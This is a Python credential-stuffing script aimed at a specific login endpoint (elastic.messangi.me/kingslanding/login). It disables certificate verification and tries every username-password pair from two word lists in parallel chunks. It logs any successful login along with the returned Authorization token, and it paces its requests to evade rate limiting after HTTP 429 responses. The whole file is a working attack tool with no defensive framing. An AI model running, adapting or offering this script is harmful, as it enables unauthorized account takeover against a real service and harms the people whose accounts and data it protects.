import json,ssl,sys,time,urllib.request,urllib.error
off=int(sys.argv[1]); idx=int(sys.argv[2]); ln=int(sys.argv[3])
users=[l.strip() for l in open('users.txt') if l.strip()]
pws=[l.strip() for l in open('pws.txt') if l.strip()]
cands=[(u,p) for u in users for p in pws]
blk=cands[off+idx*ln: off+idx*ln+ln]
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
URL="https://elastic.messangi.me/kingslanding/login"
hits=[]; codes={}
for n,(u,p) in enumerate(blk):
    data=json.dumps({"username":u,"password":p}).encode()
    req=urllib.request.Request(URL,data=data,headers={"Content-Type":"application/json"})
    try:
        r=urllib.request.urlopen(req,timeout=20,context=ctx); b=r.read().decode('utf-8','replace'); c=r.status; h=dict(r.headers)
    except urllib.error.HTTPError as e:
        c=e.code; h={}; b=''
    except Exception as e:
        c='ERR'; h={}; b=str(e)[:100]
    codes[str(c)]=codes.get(str(c),0)+1
    if c in (200,202):
        hits.append({"user":u,"pw":p,"auth":h.get("Authorization"),"body":b[:400]})
        print("HIT",u,p,h.get("Authorization"),flush=True)
    if (n+1)%20==0:
        s=150 if '429' in codes and codes['429']>0 else 70
        print("prog",n+1,codes,"sleep",s,flush=True); time.sleep(s)
        codes={}
json.dump(hits,open('hits_%d.json'%off,'w'))
print("DONE",len(blk),"hits",len(hits),flush=True)
